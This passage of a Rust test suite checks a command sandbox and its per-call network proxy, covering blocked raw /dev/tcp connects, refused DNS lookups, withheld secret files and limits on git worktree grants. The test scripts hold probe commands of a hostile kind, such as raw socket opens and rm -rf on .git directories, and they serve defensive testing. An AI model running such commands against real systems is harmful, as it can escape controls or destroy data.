    configure_with(&mut h, &r, &bin, true);
    let (id, p) = h.hold_with_proxy(&r);
    for head in [
        "GET http://github.com/ HTTP/1.1\r\n\r\n",
        "GET https://api.github.com/ HTTP/1.1\r\n\r\n",
        "GET / HTTP/1.1\r\n\r\n",
        "POST http://github.com/ HTTP/1.1\r\n\r\n",
        "CONNECT github.com:443 HTTP/2\r\n\r\n",
        "CONNECT github.com:443 HTTP/1.1 x\r\n\r\n",
        "CONNECT github.com:443\r\n\r\n",
    ] {
        let a = ask_proxy(p, head.as_bytes());
        assert!(a.starts_with("HTTP/1.1 403"), "{head:?} was served: {a:?}");
    }
    h.release_held(&r, &id);
    h.close();
}

#[test]
fn a_credentialed_call_reaches_the_network_only_through_its_proxy() {
    // Row 5, and the flip of host#35's FINDING row: under v1 the profile allowed `(remote tcp "*:443")`, so a
    // credentialed call reached any HTTPS host DIRECTLY, GitHub's own address included, and that row asserted it did.
    // The profile now allows one address, the call's proxy port, so both raw connects must fail and only the proxy's
    // list reaches anything. The addresses are resolved here, outside the call, because the call no longer can.
    if !cfg!(target_os = "macos") {
        return;
    }
    use std::net::ToSocketAddrs;
    let Some(gh_ip) = ("github.com", 443).to_socket_addrs().ok().and_then(|mut a| a.find(|a| a.is_ipv4())) else {
        eprintln!("github.com does not resolve here; the row is not measured");
        return;
    };
    let Some(ex_ip) = ("example.com", 443).to_socket_addrs().ok().and_then(|mut a| a.find(|a| a.is_ipv4())) else {
        eprintln!("example.com does not resolve here; the row is not measured");
        return;
    };
    let (_d, r) = root();
    let body = format!(
        "(exec 3<>/dev/tcp/{gh}/443) 2>/dev/null && echo raw-github-443\n\
         (exec 4<>/dev/tcp/{ex}/443) 2>/dev/null && echo raw-third-party-443\n\
         P=${{HTTPS_PROXY##*:}}\n\
         (exec 5<>/dev/tcp/127.0.0.1/$P; printf 'CONNECT github.com:443 HTTP/1.1\\r\\n\\r\\n' >&5; read -r l <&5; \
           echo \"via-proxy-listed: $l\")\n\
         (exec 6<>/dev/tcp/127.0.0.1/$P; printf 'CONNECT example.com:443 HTTP/1.1\\r\\n\\r\\n' >&6; read -r l <&6; \
           echo \"via-proxy-unlisted: $l\")",
        gh = gh_ip.ip(),
        ex = ex_ip.ip()
    );
    let (_b, bin) = fake_program("gh", &body);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    // Control: unsandboxed and without the credential, GitHub's own 443 is reachable from this machine.
    configure_with(&mut h, &r, &bin, false);
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r }));
    if !text(&h.read_all(&d["stdout"])).contains("raw-github-443") {
        eprintln!("github.com:443 is unreachable from this machine; the row is not measured");
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred }));
    let out = text(&h.read_all(&d["stdout"]));
    assert!(!out.contains("raw-github-443"), "a credentialed call reached GitHub's own 443 around its proxy: {out}");
    assert!(!out.contains("raw-third-party-443"), "a credentialed call reached a third party's 443 directly: {out}");
    assert!(out.contains("via-proxy-listed: HTTP/1.1 "), "the call's proxy was never spoken to: {out}");
    assert!(!out.contains("via-proxy-listed: HTTP/1.1 403"), "the call's proxy refused a listed host: {out}");
    assert!(out.contains("via-proxy-unlisted: HTTP/1.1 403"), "the proxy admitted a third party: {out}");
    h.close();
}

#[test]
fn another_calls_proxy_port_is_unreachable_from_this_call() {
    // Row 6. Each call's profile names its OWN proxy port. A second call's proxy is a real listener on this machine
    // while this one runs, so it is exactly what a missing "only mine" would expose; the call's own port answering in
    // the same run is the control that the probe itself works.
    if !cfg!(target_os = "macos") {
        return;
    }
    let (_d, r) = root();
    let (_b, bin) = fake_program("gh", &proxy_body(&r));
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let (held, other) = h.hold_with_proxy(&r);
    std::fs::write(r.join("other-port"), other.to_string()).unwrap();
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/probe"], "cwd": r,
                              "credential": { "provider": "github", "manifest": gh_manifest_hash() } }));
    let out = text(&h.read_all(&d["stdout"]));
    assert!(
        out.contains(&format!("other={other}")),
        "the probe did not read the second call's port, so the row proves nothing: {out}"
    );
    assert!(
        out.contains("own-rc=0"),
        "the call's own proxy is not reachable from it, so the row proves nothing: {out}"
    );
    assert!(!out.contains("other-rc=0"), "a second call's proxy port was reachable from this call: {out}");
    h.release_held(&r, &held);
    h.close();
}

#[test]
fn a_proxy_listener_closes_when_its_call_ends() {
    // Row 7, the half the row above does not measure: closed by the time `done` is delivered, while another call's
    // proxy in the same host is open. A listener that closed only with the session would pass "closed eventually".
    if !cfg!(target_os = "macos") {
        return;
    }
    let (_d, r) = root();
    let (_b, bin) = fake_program("gh", &proxy_body(&r));
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/short"], "cwd": r,
                              "credential": { "provider": "github", "manifest": gh_manifest_hash() } }));
    let short = text(&h.read_all(&d["stdout"]));
    let ended: u16 = short
        .split("proxy=http://127.0.0.1:")
        .nth(1)
        .and_then(|s| s.split(|c: char| !c.is_ascii_digit()).next())
        .and_then(|s| s.parse().ok())
        .unwrap_or_else(|| panic!("the call printed no proxy port: {short:?}"));
    let (held, live) = h.hold_with_proxy(&r);
    assert!(
        std::net::TcpStream::connect(("127.0.0.1", live)).is_ok(),
        "the running call's proxy does not answer, so the closed one below proves nothing"
    );
    assert!(
        std::net::TcpStream::connect(("127.0.0.1", ended)).is_err(),
        "the proxy of a call that ended outlived it while another call runs"
    );
    h.release_held(&r, &held);
    h.close();
}

#[test]
fn an_oversized_or_slow_head_is_dropped_within_the_deadline() {
    // Row 8. A head over 8 KiB is dropped unanswered, and one that begins and stops is closed inside the 10 s
    // deadline: a connection into the call must not be holdable by a client that never finishes its request.
    if !cfg!(target_os = "macos") {
        return;
    }
    let (_d, r) = root();
    let (_b, bin) = fake_program("gh", &proxy_body(&r));
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let (id, p) = h.hold_with_proxy(&r);
    let mut head = b"CONNECT github.com:443 HTTP/1.1\r\nX: ".to_vec();
    head.extend(std::iter::repeat_n(b'a', window_ml_host::proxy::MAX_HEAD + 1024));
    assert_eq!(ask_proxy(p, &head), "", "an oversized head got an answer");
    let mut slow = std::net::TcpStream::connect(("127.0.0.1", p)).unwrap();
    slow.set_read_timeout(Some(Duration::from_secs(20))).unwrap();
    slow.write_all(b"CONNECT github.com:443 HT").unwrap();
    let t0 = std::time::Instant::now();
    let mut buf = [0u8; 64];
    let n = slow.read(&mut buf).expect("the proxy held a slow head past its deadline");
    assert_eq!(n, 0, "a slow head got an answer: {:?}", text(&buf[..n]));
    assert!(t0.elapsed() < Duration::from_secs(15), "the deadline took {:?}", t0.elapsed());
    h.release_held(&r, &id);
    h.close();
}

#[test]
fn a_credentialed_call_cannot_look_a_name_up() {
    // Row 9. The proxy resolves the listed names in the host, so the call needs no resolver, and the profile drops
    // the resolver's socket (mDNSResponder). The row measures the FAILURE's kind: a call that still resolved would be
    // stopped later, at the connect, by the address rule ("Operation not permitted"), so a resolution failure is what
    // tells the two apart and what fails when the resolver goes back into the profile.
    if !cfg!(target_os = "macos") {
        return;
    }
    let (_d, r) = root();
    let body = "(exec 3<>/dev/tcp/github.com/443) 2>&1; echo \"name-rc=$?\"\n\
                P=${HTTPS_PROXY##*:}\n\
                (exec 4<>/dev/tcp/127.0.0.1/$P) 2>&1; echo \"proxy-rc=$?\"";
    let (_b, bin) = fake_program("gh", body);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r,
                              "credential": { "provider": "github", "manifest": gh_manifest_hash() } }));
    let out = format!("{}{}", text(&h.read_all(&d["stdout"])), text(&h.read_all(&d["stderr"])));
    assert!(out.contains("proxy-rc=0"), "the call's own proxy port did not answer, so the row proves nothing: {out}");
    assert!(!out.contains("name-rc=0"), "a credentialed call resolved a name: {out}");
    assert!(
        !out.to_lowercase().contains("operation not permitted"),
        "a name connect was stopped by the address rule, so the lookup itself still worked: {out}"
    );
    assert!(
        ["nodename", "servname", "name or service", "resolve", "resolv"].iter().any(|m| out.to_lowercase().contains(m)),
        "the failure does not name a resolution error: {out}"
    );
    h.close();
}

#[test]
fn tls_reaches_a_listed_host_through_the_proxy_and_an_unlisted_one_is_refused() {
    // Row 10. The TLS client the exec set carries is git, and it honours HTTPS_PROXY with CONNECT: a listed name's
    // handshake completes with the certificate checked in the child (trustd is the one mach service the profile
    // keeps), and an unlisted name's CONNECT is refused by the proxy. A real `gh api /rate_limit` is not run here:
    // the suite must not spend the person's token; mlbox's measurement handover covers that half.
    if !cfg!(target_os = "macos") {
        return;
    }
    let (_d, r) = root();
    let body = "echo \"proxy=$HTTPS_PROXY\"\n\
                o=$(git ls-remote https://github.com/wanderdev0/window-ml-host HEAD 2>&1); echo \"listed-rc=$?\"; \
                  echo \"listed-out=${o:0:200}\"\n\
                o=$(git ls-remote https://example.com/x 2>&1); echo \"unlisted-rc=$?\"; echo \"unlisted-out=${o:0:200}\"";
    let (_b, bin) = fake_program("gh", body);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    // Control: unsandboxed, the same read of the same listed repository works, so a failure below is the profile's.
    configure_with(&mut h, &r, &bin, false);
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r }));
    if !text(&h.read_all(&d["stdout"])).contains("listed-rc=0") {
        eprintln!("github.com is unreachable from this machine; the row is not measured");
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred }));
    let out = text(&h.read_all(&d["stdout"]));
    let err = text(&h.read_all(&d["stderr"]));
    let both = format!("{out}{err}");
    assert!(out.contains("proxy=http://127.0.0.1:"), "the call has no proxy to route through: {both}");
    assert!(out.contains("listed-rc=0"), "TLS to a listed host did not complete through the proxy: {both}");
    let sha = out
        .lines()
        .find_map(|l| l.strip_prefix("listed-out="))
        .map(|l| l.split_whitespace().next().unwrap_or("").len())
        .unwrap_or(0);
    assert_eq!(sha, 40, "git did not report a commit for the listed host, so the handshake is not proven: {both}");
    assert!(!out.contains("unlisted-rc=0"), "an unlisted host was reached through the proxy: {both}");
    assert!(
        both.contains("403") || both.to_lowercase().contains("unable to access"),
        "the unlisted read did not fail at the proxy: {both}"
    );
    h.close();
}

// --- the diff of a call (H13): the work tree before and after, the body held, the summary in done ---

/// Makes `r` a repository with `files` committed.
fn committed(r: &Path, files: &[(&str, &str)]) {
    for (name, body) in files {
        std::fs::write(r.join(name), body).unwrap();
    }
    for args in [&["init", "-q"][..], &["add", "-f", "."], &["commit", "-q", "-m", "c"]] {
        let ok = Command::new("git")
            .args(["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false"])
            .args(args)
            .current_dir(r)
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .status()
            .unwrap()
            .success();
        assert!(ok, "git {args:?}");
    }
}

#[test]
fn a_call_in_a_repository_reports_what_changed_during_it_with_the_body_held() {
    let (_d, r) = root();
    committed(&r, &[("a.txt", "one\n"), ("old.log", "x\n")]);
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", "echo uno > a.txt; rm old.log; echo n > n.txt"], "cwd": r }));
    assert_eq!(d["ok"], true, "{d}");
    assert!(d.get("diffReason").is_none(), "{d}");
    assert_eq!(d["diff"]["summary"], "edited a.txt (+1 \u{2212}1); added n.txt (+1 \u{2212}0); deleted old.log", "{d}");
    assert_eq!(d["diff"]["fromHead"], false);
    assert!(d["diff"]["ptr"].as_str().unwrap().starts_with("out:"), "{d}");
    let body = text(&h.read_all(&d["diff"]));
    assert!(body.starts_with("changed during this call (by this call or any other process):\n"), "{body}");
    assert!(body.contains("-one\n+uno\n"), "{body}");
    assert_eq!(body.len() as u64, d["diff"]["size"].as_u64().unwrap());
    // Nothing of the call's snapshot is left in the repository.
    let st = Command::new("git").args(["status", "--porcelain"]).current_dir(&r).output().unwrap();
    assert_eq!(text(&st.stdout), " M a.txt\n D old.log\n?? n.txt\n");
    h.close();
}

#[test]
fn a_tracked_secret_the_call_changes_is_listed_with_its_contents_withheld() {
    let (_d, r) = root();
    committed(&r, &[(".env", "API_KEY=sk-live-0123\n"), ("a.txt", "one\n")]);
    let mut h = Host::start();
    // Unsandboxed: the sandbox never lets a call write a held name, and the row is about a call that did.
    h.ok("configure", json!({ "roots": [r], "sandbox": false }));
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", "echo API_KEY=rotated > .env; cp .env notes.txt"], "cwd": r }));
    assert_eq!(d["diff"]["summary"], "changed .env (contents withheld); changed notes.txt (contents withheld)", "{d}");
    let body = text(&h.read_all(&d["diff"]));
    assert!(!body.contains("sk-live") && !body.contains("rotated"), "{body}");
    h.close();
}

#[test]
fn a_call_outside_a_repository_has_a_null_diff_with_the_reason() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let (_, d) = h.run(json!({ "argv": ["true"], "cwd": r }));
    assert_eq!(d["diff"], Value::Null, "{d}");
    assert_eq!(d["diffReason"], "not a git repository");
    h.close();
}

#[test]
fn every_stage_of_a_pipe_reports_the_pipes_diff() {
    let (_d, r) = root();
    committed(&r, &[("a.txt", "one\n")]);
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let a = h.ok("spawn", json!({ "argv": ["sh", "-c", "echo two > a.txt; echo a"], "cwd": r }))["id"]
        .as_str()
        .unwrap()
        .to_string();
    let b =
        h.ok("spawn", json!({ "argv": ["sh", "-c", "cat; sleep 1"], "cwd": r }))["id"].as_str().unwrap().to_string();
    h.ok("pipe", json!({ "ids": [a, b] }));
    for id in [&a, &b] {
        let d = h.done(id);
        assert_eq!(d["diff"]["summary"], "edited a.txt (+1 \u{2212}1)", "{id}: {d}");
    }
    h.close();
}

#[test]
fn a_sandboxed_call_cannot_read_the_scratch_its_report_is_compared_with() {
    let (_d, r) = root();
    committed(&r, &[("a.txt", "one\n")]);
    let tmp = tempfile::tempdir().unwrap();
    let tmp_path = tmp.path().canonicalize().unwrap();
    let mut h = Host::start_with_env(&[("TMPDIR", tmp_path.to_str().unwrap())]);
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let store = std::fs::read_dir(&tmp_path)
        .unwrap()
        .flatten()
        .map(|e| e.path())
        .find(|p| p.file_name().unwrap().to_string_lossy().starts_with("wmlhost-"))
        .expect("the session's store");
    let snap = store.join("snap");
    // macOS denies the read; Linux masks the directory with an empty tmpfs. Either way the call sees none of the
    // scratch (which holds the first snapshot while the call runs), and what it writes there never reaches it.
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", "ls -A \"$1\"; touch \"$1/planted\"", "_", snap], "cwd": r }));
    let out = text(&h.read_all(&d["stdout"]));
    let err = text(&h.read_all(&d["stderr"]));
    if cfg!(target_os = "macos") {
        assert_eq!(d["ok"], false, "the call listed its own scratch: {d}");
        assert!(err.contains("not permitted"), "{err}");
    }
    assert_eq!(out, "", "the call listed its own scratch: {d}");
    assert!(snap.is_dir() && !snap.join("planted").exists(), "the call wrote into the store's snap/");
    assert_eq!(d["diff"]["summary"], "nothing changed during this call");
    h.close();
}

#[test]
fn a_pipe_snapshots_only_its_first_stages_repository() {
    let (_d, r) = root();
    let (first, other) = (r.join("first"), r.join("other"));
    for (dir, file) in [(&first, "a.txt"), (&other, "b.txt")] {
        std::fs::create_dir(dir).unwrap();
        committed(dir, &[(file, "one\n")]);
    }
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "sandbox": false }));
    let a = h.ok("spawn", json!({ "argv": ["echo", "x"], "cwd": first }))["id"].as_str().unwrap().to_string();
    let b = h.ok("spawn", json!({ "argv": ["sh", "-c", "cat > /dev/null; echo two > b.txt"], "cwd": other }))["id"]
        .as_str()
        .unwrap()
        .to_string();
    h.ok("pipe", json!({ "ids": [a, b] }));
    for id in [&a, &b] {
        let d = h.done(id);
        // The second stage's edit is in another repository, which the pipe's one snapshot does not cover.
        assert_eq!(d["diff"]["summary"], "nothing changed during this call", "{id}: {d}");
    }
    assert_eq!(std::fs::read_to_string(other.join("b.txt")).unwrap(), "two\n");
    h.close();
}

// --- the grant of one `git worktree add`, `prune` or `remove` (src/grant.rs) ---

/// A repository with one commit at the top of a root, and a session on it.
fn grant_repo(files: &[(&str, &str)]) -> (tempfile::TempDir, PathBuf, Host) {
    let (d, r) = root();
    committed(&r, files);
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    (d, r, h)
}

/// Whether this host offers the grant: always where a credentialed call could run, which is where CI runs these rows.
fn offers_grant(h: &mut Host) -> bool {
    let runs = h.sandbox_available();
    let hello = h.ok("hello", json!({}));
    // Asserted, so that a host that stopped offering it does not pass these rows by running none of them.
    let offers = runs && (cfg!(target_os = "macos") || hello["sandbox"]["landlockAbi"].is_number());
    assert_eq!(hello["grants"], if offers { json!(["git-worktree"]) } else { json!([]) }, "{hello}");
    offers
}

/// spawn, then `start` with the grant.
fn with_grant(h: &mut Host, cwd: &Path, argv: &[&str], extra: Value) -> Result<Value, (String, String)> {
    let mut a = json!({ "argv": argv, "cwd": cwd });
    for (k, v) in extra.as_object().into_iter().flatten() {
        a[k] = v.clone();
    }
    let f = h.ok("spawn", a);
    let id = f["id"].as_str().unwrap().to_string();
    h.call("start", json!({ "id": id, "grant": { "kind": "git-worktree" } }))?;
    Ok(h.done(&id))
}

fn worktree(h: &mut Host, r: &Path, args: &[&str]) -> Result<Value, (String, String)> {
    let argv: Vec<&str> = ["git", "worktree"].iter().chain(args).copied().collect();
    with_grant(h, r, &argv, json!({}))
}

#[test]
fn a_worktree_is_added_pruned_and_removed_with_the_grant_and_not_without() {
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    if !offers_grant(&mut h) {
        return h.close();
    }
    // The control: the same command with no grant writes no `.git/worktrees/<name>/commondir` on macOS, and on Linux it
    // runs, since a directory that did not exist when the call started is not held there (docs/SANDBOX.md).
    if cfg!(target_os = "macos") {
        let (_, d) = h.run(json!({ "argv": ["git", "worktree", "add", "control"], "cwd": r }));
        assert_ne!(d["code"], 0, "{d}");
        assert!(d.get("grant").is_none(), "{d}");
    }
    let d = worktree(&mut h, &r, &["add", "wt"]).unwrap();
    let named = |n: &str| json!({ "root": r, "name": n });
    assert_eq!(d["code"], 0, "{d}: {}", text(&h.read_all(&d["stderr"])));
    let entry = named(".git/worktrees/wt");
    assert_eq!(d["grant"], json!({ "kind": "git-worktree", "entry": entry, "folder": named("wt"), "unexpected": [] }));
    assert_eq!(d["protectedChanged"], json!([]), "what the command is for is in `grant` alone: {d}");
    assert_eq!(d["envelope"], json!({ "write": "none", "exec": "program-only" }), "{d}");
    assert_eq!(std::fs::read_to_string(r.join("wt/a.txt")).unwrap(), "a\n");
    // Its folder gone, `prune` removes the entry and leaves the directory.
    std::fs::remove_dir_all(r.join("wt")).unwrap();
    let d = worktree(&mut h, &r, &["prune"]).unwrap();
    assert_eq!(d["code"], 0, "{d}");
    assert_eq!(d["grant"], json!({ "kind": "git-worktree", "entry": null, "folder": null, "unexpected": [] }));
    assert_eq!(std::fs::read_dir(r.join(".git/worktrees")).unwrap().count(), 0, "empty, and there");
    // `remove` takes the folder with what git ignores in it, a default secret name included, and its entry.
    let d = worktree(&mut h, &r, &["add", "--no-track", "-b", "topic", "./sub", "HEAD"]).unwrap();
    assert_eq!(d["code"], 0, "{d}: {}", text(&h.read_all(&d["stderr"])));
    std::fs::write(r.join(".git/info/exclude"), ".env\nbuild/\n").unwrap();
    std::fs::create_dir(r.join("sub/build")).unwrap();
    std::fs::write(r.join("sub/build/out"), "x").unwrap();
    std::fs::write(r.join("sub/.env"), "x").unwrap();
    let d = worktree(&mut h, &r, &["remove", "sub"]).unwrap();
    assert_eq!(d["code"], 0, "{d}: {}", text(&h.read_all(&d["stderr"])));
    assert_eq!(d["grant"], json!({ "kind": "git-worktree", "entry": null, "folder": null, "unexpected": [] }));
    assert!(!r.join("sub").exists() && !r.join(".git/worktrees/sub").exists());
    assert_eq!(std::fs::read_to_string(r.join("a.txt")).unwrap(), "a\n");
    h.close();
}

#[test]
fn a_relative_worktree_path_is_judged_as_the_place_it_leads_to() {
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    if !offers_grant(&mut h) {
        return h.close();
    }
    let (_o, outside) = root();
    std::fs::create_dir(r.join("sub")).unwrap();
    std::os::unix::fs::symlink(&outside, r.join("out")).unwrap();
    std::os::unix::fs::symlink(r.join("sub"), r.join("in")).unwrap();
    for (given, name) in [("wt", "wt"), ("sub/wt", "sub/wt"), ("./sub/w2", "sub/w2")] {
        let d = worktree(&mut h, &r, &["add", "-b", &name.replace('/', "-"), given]).unwrap();
        assert_eq!(d["grant"]["folder"], json!({ "root": r, "name": name }), "{given}: {d}");
    }
    // From a folder further down.
    let d = with_grant(&mut h, &r.join("sub"), &["git", "worktree", "add", "../w3"], json!({})).unwrap();
    assert_eq!(d["grant"]["folder"], json!({ "root": r, "name": "w3" }), "{d}");
    let absolute = |n: &str| r.join(n).to_string_lossy().into_owned();
    for (given, why) in [
        ("out/wt", "a part of the path is a symlink"),
        (&absolute("out/wt"), "a part of the path is a symlink"),
        ("in/wt", "a part of the path is a symlink"),
        ("../wt", "the path is not below a root"),
        (outside.join("wt").to_str().unwrap(), "the path is not below a root"),
    ] {
        let e = worktree(&mut h, &r, &["add", given]).unwrap_err();
        assert_eq!((e.0.as_str(), e.1.as_str()), ("GrantRefused", why), "{given}");
    }
    assert_eq!(std::fs::read_dir(&outside).unwrap().count(), 0);
    h.close();
}

#[test]
fn a_grant_reaches_no_hidden_path_no_protected_or_secret_name_and_no_folder_of_uploads() {
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    if !offers_grant(&mut h) {
        return h.close();
    }
    for d in ["private", "window-ml-files/s1"] {
        std::fs::create_dir_all(r.join(d)).unwrap();
    }
    let hide = json!({ "hideList": [{ "effect": "hide", "pattern": format!("{}/private", r.display()), "id": "p1" }] });
    let (hidden, name) = ("a rule of the person's hide list holds the path", "the path has a protected name in it");
    for (given, extra, why) in [
        ("private/wt", hide.clone(), hidden),
        ("private", hide.clone(), "something is at the path already"),
        (".env", json!({}), name),
        (".env.local", json!({}), name),
        (".claude", json!({}), name),
        (".vscode/wt", json!({}), name),
        ("window-ml-files/s1/wt", json!({}), "the path is in a folder of uploads"),
        (".git/wt", json!({}), "the path is in a git directory"),
    ] {
        if given == ".vscode/wt" {
            std::fs::create_dir(r.join(".vscode")).unwrap();
        }
        let e = with_grant(&mut h, &r, &["git", "worktree", "add", given], extra).unwrap_err();
        assert_eq!(e.0, "GrantRefused", "{given}: {e:?}");
        // A path that is hidden and there may be refused for either.
        assert!(e.1 == why || (given == "private" && e.1 == hidden), "{given}: {e:?}");
    }
    assert!(!r.join(".git/worktrees").exists(), "a refusal by the path makes nothing");
    // The same for a folder to remove: what it holds stays when a rule holds it, or it is one of uploads.
    let d = worktree(&mut h, &r, &["add", "wt"]).unwrap();
    assert_eq!(d["code"], 0, "{d}");
    std::fs::write(r.join(".git/info/exclude"), "keep\nwindow-ml-files/\n").unwrap();
    std::fs::write(r.join("wt/keep"), "x").unwrap();
    let keep = json!({ "hideList": [{ "effect": "hide", "pattern": format!("{}/*/keep", r.display()), "id": "p2" }] });
    let remove = ["git", "worktree", "remove", "wt"];
    let e = with_grant(&mut h, &r, &remove, keep).unwrap_err();
    assert_eq!(e, ("GrantRefused".into(), "a rule of the person's hide list holds something in the path".into()));
    std::fs::create_dir(r.join("wt/window-ml-files")).unwrap();
    let e = with_grant(&mut h, &r, &remove, json!({})).unwrap_err();
    assert_eq!(e, ("GrantRefused".into(), "the path holds a folder of uploads".into()));
    assert!(r.join("wt/keep").exists());
    h.close();
}

/// Runs `script` with `sh` under what a call with `lift` gets, and with every program allowed: what holds is the
/// sandbox alone. Returns the names the script printed.
fn under_lift(r: &Path, lift: &window_ml_host::grant::Lift, script: &str) -> Vec<String> {
    use window_ml_host::{kept, sandbox};
    let mut av = sandbox::probe();
    let wml = env!("CARGO_BIN_EXE_wmlhost");
    let abi = Command::new(wml).arg("landlock-abi").output().unwrap();
    av.landlock_abi = text(&abi.stdout).trim().parse().ok().filter(|n| cfg!(target_os = "linux") && *n > 0);
    let tmp = tempfile::tempdir().unwrap();
    let plan = sandbox::Plan {
        roots: vec![r.to_path_buf()],
        tmp: tmp.path().canonicalize().unwrap(),
        hidden: vec![],
        allow_read: vec![],
        home: None,
        outlives_host: false,
        write: sandbox::WriteScope::None,
        exec: sandbox::ExecScope::Any,
        proxy: None,
        proxy_socket: None,
        kept: kept::find(&[r.to_path_buf()]).unwrap(),
    };
    // Each line of the script is `<name>: <command>`; the name is printed when the command exits 0.
    let lines = script.lines().map(str::trim).filter(|l| !l.is_empty());
    let body: String = lines
        .map(|l| l.split_once(": ").unwrap())
        .map(|(name, command)| format!("( {command} ) >/dev/null 2>&1 && echo {name}\n"))
        .collect();
    let sh = Path::new("/bin/sh").canonicalize().unwrap();
    let none = sandbox::Hides::default();
    let args = ["-c".to_string(), format!("{body}echo end")];
    let (prog, args) =
        sandbox::wrap_granted(&av, &plan, &none, Some(lift), &Default::default(), &sh, &args, r).unwrap();
    // The library names its own binary for `exec-under`; here that is this test's.
    let me = std::env::current_exe().unwrap();
    let args = args.into_iter().map(|a| if Path::new(&a) == me { wml.into() } else { a });
    let out = Command::new(prog).args(args).current_dir(r).output().unwrap();
    let mut names: Vec<String> = text(&out.stdout).lines().map(String::from).collect();
    assert_eq!(names.pop().as_deref(), Some("end"), "the script ran: {}", text(&out.stderr));
    names
}

/// A repository with a worktree `wt`, a second one `old`, and directories and files next to them.
fn two_worktrees() -> (tempfile::TempDir, PathBuf) {
    let (d, r) = root();
    std::fs::create_dir(r.join("dir")).unwrap();
    committed(&r, &[("a.txt", "a\n"), ("dir/b.txt", "b\n")]);
    for w in ["wt", "old"] {
        assert!(Command::new("git").args(["worktree", "add", "-q", w]).current_dir(&r).status().unwrap().success());
    }
    std::fs::create_dir(r.join("empty")).unwrap();
    std::fs::create_dir(r.join(".git/worktrees/bare")).unwrap();
    for f in ["wt/.env", "wt/.envrc"] {
        std::fs::write(r.join(f), "x").unwrap();
    }
    (d, r)
}

#[test]
fn what_an_add_with_the_grant_may_write_is_its_folder_its_entry_and_the_new_branch() {
    let mut h = Host::start();
    let run = offers_grant(&mut h);
    h.close();
    if !run {
        return;
    }
    let (_d, r) = two_worktrees();
    let git = r.join(".git");
    let trees = git.join("worktrees");
    std::fs::create_dir(r.join("new")).unwrap();
    let lift = window_ml_host::grant::Lift::Add {
        git: git.clone(),
        existing: ["wt", "old", "bare"].map(|n| trees.join(n)).to_vec(),
        folder: r.join("new"),
        entry: trees.join("new"),
    };
    let got = under_lift(
        &r,
        &lift,
        "folder: echo x > new/f && mkdir new/d
         gitfile: echo x > new/.git
         entry: mkdir .git/worktrees/new && echo x > .git/worktrees/new/commondir
         branch: echo x > .git/refs/heads/new
         top: echo x > top
         topdir: mkdir topdir
         edit: echo x >> a.txt
         sibling: echo x > dir/x
         otherfolder: echo x > old/x
         rmdir: rmdir empty
         config: echo x >> .git/config
         hook: echo x > .git/hooks/post-checkout
         oldentry: echo x >> .git/worktrees/old/HEAD
         oldgone: rm .git/worktrees/old/HEAD
         oldmoved: mv .git/worktrees/bare .git/worktrees/bare2
         oldrmdir: rmdir .git/worktrees/bare
         outside: echo x > ../outside-of-the-root",
    );
    assert_eq!(got, ["folder", "gitfile", "entry", "branch"]);
    // The one name in `.git/worktrees`: on macOS no other can be made; on Linux one can, and `done.grant` names it.
    let other = under_lift(&r, &lift, "other: mkdir .git/worktrees/other");
    assert_eq!(other.is_empty(), cfg!(target_os = "macos"), "{other:?}");
}

#[test]
fn what_a_remove_with_the_grant_may_do_is_remove_its_folder_and_its_entry() {
    let mut h = Host::start();
    let run = offers_grant(&mut h);
    h.close();
    if !run {
        return;
    }
    let (_d, r) = two_worktrees();
    let trees = r.join(".git/worktrees");
    let lift = window_ml_host::grant::Lift::Remove {
        folder: r.join("wt"),
        beside: window_ml_host::grant::beside(&r.join("wt")).unwrap(),
        entry: trees.join("wt"),
        others: ["old", "bare"].map(|n| trees.join(n)).to_vec(),
    };
    let got = under_lift(
        &r,
        &lift,
        "new: echo x > wt/new
         newdir: mkdir wt/newdir
         edit: echo x >> wt/a.txt
         moved: mv wt/a.txt wt/c.txt
         movedout: mv wt moved
         top: echo x > top
         topdir: mkdir topdir
         topfile: rm -f a.txt
         empty: rmdir empty
         old: rm -f old/a.txt
         bare: rmdir .git/worktrees/bare
         oldentry: rm -f .git/worktrees/old/HEAD
         entryedit: echo x >> .git/worktrees/wt/HEAD
         head: rm -f .git/HEAD
         index: rm -f .git/index
         hooks: rm -rf .git/hooks
         names: ls -ld wt/.env
         folder: rm -rf wt
         entry: rm -rf .git/worktrees/wt",
    );
    assert_eq!(got, ["names", "folder", "entry"]);
